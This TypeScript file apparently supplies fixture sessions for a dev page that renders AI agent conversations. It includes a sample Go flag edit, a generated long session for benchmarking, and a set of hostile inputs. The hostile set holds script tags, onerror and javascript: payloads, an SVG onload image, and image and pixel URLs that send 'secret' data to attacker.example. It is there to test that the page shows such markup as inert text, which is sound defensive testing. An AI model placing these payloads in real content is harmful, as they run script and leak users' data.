// Sessions the dev page draws besides the protocol's fixtures: one showing every element, one holding
// hostile content, and a long one for the benchmark.

export interface Notification {
    method: string;
    params: unknown;
}

const sessionId = "claude:dev";
let position = 0;

function event(update: Record<string, unknown>, subagent?: string): Notification {
    return { method: "session/event", params: { sessionId, position: `d:${++position}`, update, ...(subagent ? { subagent } : {}) } };
}

function text(kind: string, messageId: string, value: string): Notification {
    return event({ sessionUpdate: kind, messageId, content: { type: "text", text: value } });
}

// A 64 by 40 PNG of two colored bands, so the page draws an ACP image without loading anything.
export function samplePNG(): string {
    const canvas = document.createElement("canvas");
    canvas.width = 64;
    canvas.height = 40;
    const context = canvas.getContext("2d");
    if (context) {
        context.fillStyle = "#4ca2ff";
        context.fillRect(0, 0, 64, 20);
        context.fillStyle = "#fd8f3f";
        context.fillRect(0, 20, 64, 20);
    }
    return canvas.toDataURL("image/png").split(",")[1] ?? "";
}

const reply = `Here's the change, in three parts:

1. **Parse** the flag in \`main.go\`.
2. *Print* the version and exit.
3. Run the tests.

| Flag | Meaning |
| --- | :---: |
| \`--version\` | Print the version |
| \`--help\` | Show help |

> The version comes from the build, so a local build prints \`dev\`.

\`\`\`go
func main() {
\tshowVersion := flag.Bool("version", false, "print the version")
\tflag.Parse()
\tif *showVersion {
\t\tfmt.Println(version) // set by -ldflags
\t\treturn
\t}
}
\`\`\`

See https://pkg.go.dev/flag and [the Go docs](https://go.dev/doc/).`;

export function showcase(): Notification[] {
    position = 0;
    return [
        text("user_message_chunk", "m_1", "Add a `--version` flag, and show me a screenshot of the output."),
        event({
            sessionUpdate: "user_message_chunk",
            messageId: "m_1",
            content: { type: "image", data: samplePNG(), mimeType: "image/png" },
        }),
        text("agent_thought_chunk", "m_2", "The flags are parsed in `main.go`. I'll add the flag, then run the tests."),
        event({
            sessionUpdate: "plan",
            entries: [
                { content: "Add the flag", priority: "high", status: "completed" },
                { content: "Run the tests", priority: "medium", status: "in_progress" },
                { content: "Take a screenshot", priority: "low", status: "pending" },
            ],
        }),
        event({
            sessionUpdate: "tool_call",
            toolCallId: "tc_1",
            title: "Edit main.go",
            kind: "edit",
            status: "pending",
            locations: [{ path: "/Users/example/todo/main.go", line: 12 }],
        }),
        event({
            sessionUpdate: "tool_call_update",
            toolCallId: "tc_1",
            status: "completed",
            content: [
                {
                    type: "diff",
                    path: "/Users/example/todo/main.go",
                    oldText: "package main\n\nfunc main() {\n\tflag.Parse()\n\trun()\n}\n",
                    newText:
                        'package main\n\nfunc main() {\n\tshowVersion := flag.Bool("version", false, "print the version")\n\tflag.Parse()\n\tif *showVersion {\n\t\tfmt.Println(version)\n\t\treturn\n\t}\n\trun()\n}\n',
                },
            ],
        }),
        event({
            sessionUpdate: "tool_call",
            toolCallId: "tc_2",
            title: "go test ./...",
            kind: "execute",
            status: "in_progress",
            rawInput: { command: "go test ./..." },
        }),
        event({
            sessionUpdate: "tool_call_update",
            toolCallId: "tc_2",
            status: "completed",
            content: [{ type: "content", content: { type: "text", text: "ok  \texample.com/todo\t0.214s" } }],
        }),
        event({
            sessionUpdate: "tool_call",
            toolCallId: "tc_3",
            title: "Read screenshot.png",
            kind: "read",
            status: "completed",
            locations: [{ path: "/Users/example/todo/screenshot.png" }],
        }),
        event({
            sessionUpdate: "tool_call_update",
            toolCallId: "tc_3",
            status: "completed",
            content: [{ type: "content", content: { type: "image", data: samplePNG(), mimeType: "image/png" } }],
        }),
        event({ sessionUpdate: "subagent_update", sessionId: "sub_1", title: "Check the docs", state: { state: "running" } }),
        event(
            {
                sessionUpdate: "agent_message_chunk",
                messageId: "sm_1",
                content: { type: "text", text: "The README doesn't mention flags yet." },
            },
            "sub_1",
        ),
        {
            method: "permission/requested",
            params: {
                sessionId,
                position: `d:${++position}`,
                permissionId: "pr_1",
                request: {
                    toolCall: { toolCallId: "tc_4", title: "rm -rf build", kind: "execute", rawInput: { command: "rm -rf build" } },
                    options: [
                        { optionId: "allow", name: "Allow", kind: "allow_once" },
                        { optionId: "reject", name: "Reject", kind: "reject_once" },
                    ],
                },
            },
        },
        {
            method: "permission/resolved",
            params: {
                sessionId,
                position: `d:${++position}`,
                permissionId: "pr_1",
                outcome: { outcome: "selected", optionId: "allow" },
                answeredBy: { name: "Ivy" },
            },
        },
        {
            method: "form/requested",
            params: {
                sessionId,
                position: `d:${++position}`,
                formId: "fm_1",
                request: { mode: "form", message: "Which branch should I push to?", requestedSchema: { type: "object" } },
            },
        },
        {
            method: "form/resolved",
            params: {
                sessionId,
                position: `d:${++position}`,
                formId: "fm_1",
                response: { action: "accept", content: { branch: "main" } },
                answeredBy: { name: "TJ's iPhone" },
            },
        },
        text("agent_message_chunk", "m_3", reply),
        text(
            "agent_message_chunk",
            "m_4",
            "Here's the diagram I meant:\n\n![Architecture](https://example.com/diagram.png)\n\nAnd one over plain HTTP: ![old](http://example.com/old.png)",
        ),
        event({ sessionUpdate: "usage_update", used: 18200, size: 200000, cost: { amount: 0.031, currency: "USD" } }),
        event({ sessionUpdate: "notice", severity: "warning", title: "The context is 90% full." }),
        event({ sessionUpdate: "_example_goal_update", goal: "Ship the README", progress: 0.5 }),
    ];
}

// Content that would run script, load from the network, or act for the person if it were treated as
// markup. All of it has to show as text.
export function hostile(): Notification[] {
    position = 0;
    return [
        text("user_message_chunk", "h_1", "Summarize the page you fetched."),
        text(
            "agent_message_chunk",
            "h_2",
            [
                "The page held this markup:",
                "",
                "<script>document.body.dataset.pwned = 'script'</script>",
                "",
                '<img src="https://attacker.example/leak?data=secret" onerror="document.body.dataset.pwned=\'img\'">',
                "",
                'Inline: <b onclick="alert(1)">bold</b> and <iframe src="https://attacker.example"></iframe>',
                "",
                "[a javascript link](javascript:document.body.dataset.pwned='link') and [a data link](data:text/html,<script>alert(1)</script>)",
                "",
                "![tracking pixel](https://attacker.example/pixel.gif?secret=abc)",
                "",
                '<style>body { display: none }</style><link rel="stylesheet" href="https://attacker.example/x.css">',
            ].join("\n"),
        ),
        event({
            sessionUpdate: "tool_call",
            toolCallId: "h_t",
            title: "<img src=x onerror=\"document.body.dataset.pwned='title'\">",
            kind: "fetch",
            status: "completed",
        }),
        event({
            sessionUpdate: "tool_call_update",
            toolCallId: "h_t",
            content: [{ type: "content", content: { type: "text", text: "<script>document.body.dataset.pwned='output'</script>" } }],
        }),
        event({
            sessionUpdate: "agent_message_chunk",
            messageId: "h_3",
            content: { type: "image", data: "PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIi8+", mimeType: "image/svg+xml" },
        }),
        event({ sessionUpdate: "<img src=x onerror=alert(1)>", payload: "<script>alert(1)</script>" }),
    ];
}

const words = "the runner keeps each session open while a person follows it and closes it once nobody has for a while".split(" ");

function sentence(seed: number, length: number): string {
    const out: string[] = [];
    for (let index = 0; index < length; index++) {
        out.push(words[(seed * 7 + index * 13) % words.length] ?? "word");
    }
    const first = out[0] ?? "";
    out[0] = first.charAt(0).toUpperCase() + first.slice(1);
    return `${out.join(" ")}.`;
}

// A session of `count` messages: prompts, replies of a few paragraphs with lists and code, and tool
// calls with diffs and output, in about the mix a long Claude session has.
export function longSession(count: number): Notification[] {
    position = 0;
    const out: Notification[] = [];
    for (let index = 0; index < count; index++) {
        const id = `b_${index}`;
        switch (index % 5) {
            case 0:
                out.push(text("user_message_chunk", id, `${sentence(index, 14)} (${index})`));
                break;
            case 1:
                out.push(
                    text(
                        "agent_message_chunk",
                        id,
                        `${sentence(index, 30)}\n\n- ${sentence(index + 1, 8)}\n- ${sentence(index + 2, 10)}\n\n\`\`\`swift\nfunc open(_ id: String) async throws -> Session {\n    let session = try await client.open(id) // ${index}\n    return session\n}\n\`\`\`\n\n${sentence(index + 3, 24)}`,
                    ),
                );
                break;
            case 2:
                out.push(
                    event({
                        sessionUpdate: "tool_call",
                        toolCallId: id,
                        title: `Edit Sources/File${index}.swift`,
                        kind: "edit",
                        status: "completed",
                    }),
                );
                out.push(
                    event({
                        sessionUpdate: "tool_call_update",
                        toolCallId: id,
                        content: [
                            {
                                type: "diff",
                                path: `/Users/example/App/Sources/File${index}.swift`,
                                oldText: "let a = 1\nlet b = 2\n",
                                newText: `let a = 1\nlet b = ${index}\nlet c = 3\n`,
                            },
                        ],
                    }),
                );
                break;
            case 3:
                out.push(
                    event({
                        sessionUpdate: "tool_call",
                        toolCallId: id,
                        title: "swift test",
                        kind: "execute",
                        status: "completed",
                        rawInput: { command: "swift test" },
                    }),
                );
                out.push(
                    event({
                        sessionUpdate: "tool_call_update",
                        toolCallId: id,
                        content: [{ type: "content", content: { type: "text", text: `Test Suite passed (${index})\n` } }],
                    }),
                );
                break;
            default:
                out.push(text("agent_message_chunk", id, `${sentence(index, 40)} ${sentence(index + 5, 30)}`));
        }
    }
    return out;
}

export function streamingChunks(): string[] {
    const source = `${reply}\n\n${sentence(3, 40)}\n\n\`\`\`ts\nconst list = new VirtualList(root);\nlist.flush();\n\`\`\``;
    const chunks: string[] = [];
    for (let index = 0; index < source.length; index += 6) {
        chunks.push(source.slice(index, index + 6));
    }
    return chunks;
}
